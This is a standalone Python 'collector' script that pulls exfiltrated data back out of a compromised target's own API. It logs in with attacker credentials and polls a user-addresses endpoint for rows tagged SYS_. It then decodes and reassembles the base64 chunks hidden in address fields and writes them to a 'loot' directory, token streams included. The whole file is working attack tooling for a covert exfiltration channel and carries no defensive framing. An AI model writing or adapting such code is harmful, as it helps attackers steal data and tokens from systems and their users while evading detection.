#!/usr/bin/env python3
"""Reassemble chunked exfil written into the target's own API (address-book style field).

Env: BASE, EXFIL_PHONE, EXFIL_PASS, BASELINE_ID (max id at deploy time), LOOT_DIR.
Writes one file per stream into ./loot/.
"""
import os, re, time, base64, datetime
import requests

BASE = os.environ.get("BASE", "https://target.example")
PHONE = os.environ["EXFIL_PHONE"]
PASS = os.environ["EXFIL_PASS"]
BASELINE = int(os.environ.get("BASELINE_ID", "0"))
OUT = os.environ.get("LOOT_DIR", "loot")
UA = "Mozilla/5.0"
os.makedirs(OUT, exist_ok=True)
seen, parts = set(), {}


def log(m):
    line = "[%s] %s" % (datetime.datetime.now().strftime("%H:%M:%S"), m)
    print(line, flush=True)
    with open("collector.log", "a") as f:
        f.write(line + "\n")


def token():
    r = requests.post(BASE + "/api/app/auth/login",
                      json={"phone": PHONE, "loginPassword": PASS, "deviceType": "h5"},
                      headers={"User-Agent": UA, "Content-Type": "application/json"}, timeout=20)
    return r.json().get("token", "")


log("collector start baseline=%d" % BASELINE)
while True:
    try:
        t = token()
        if t:
            r = requests.get(BASE + "/api/app/user-addresses",
                             headers={"User-Agent": UA, "Authorization": "Bearer " + t}, timeout=20)
            # newest-first is the norm: sort ascending or headers arrive after their chunks
            rows = sorted(r.json().get("data") or [], key=lambda x: int(x.get("id") or 0))
            for a in rows:
                aid, nm = int(a.get("id") or 0), a.get("receiverName") or ""
                if not nm.startswith("SYS_") or aid in seen or aid <= BASELINE:
                    continue
                seen.add(aid)
                try:
                    dec = base64.b64decode(a.get("address", "")).decode("utf-8", "replace")
                except Exception:
                    dec = a.get("address", "")
                log("NEW %s %s :: %s" % (aid, nm, dec[:90].replace("\n", " ")))
                if nm in ("SYS_TOK_0", "SYS_TOK"):
                    parts.clear()
                m = re.match(r"SYS_([A-Z0-9]+)_(\d+)$", nm)
                if not m:
                    open(os.path.join(OUT, nm + ".txt"), "w", encoding="utf-8").write(dec)
                    continue
                tag, idx = m.group(1), int(m.group(2))
                parts.setdefault(tag, {})[idx] = dec
                d, buf, i = parts[tag], [], 0
                while i in d:
                    buf.append(d[i]); i += 1
                joined = "".join(buf)
                raw = base64.b64decode(joined + "=" * ((4 - len(joined) % 4) % 4)).decode("utf-8", "replace") \
                    if joined else ""
                open(os.path.join(OUT, tag + ".txt"), "w", encoding="utf-8").write(raw)
                if len(d[max(d)]) < 190:      # short tail = stream complete
                    log("SAVED %s chunks=%d bytes=%d" % (tag, len(buf), len(raw)))
                else:
                    log("PART %s chunks=%d" % (tag, len(buf)))
    except Exception as e:
        log("ERR " + str(e)[:90])
    time.sleep(20)
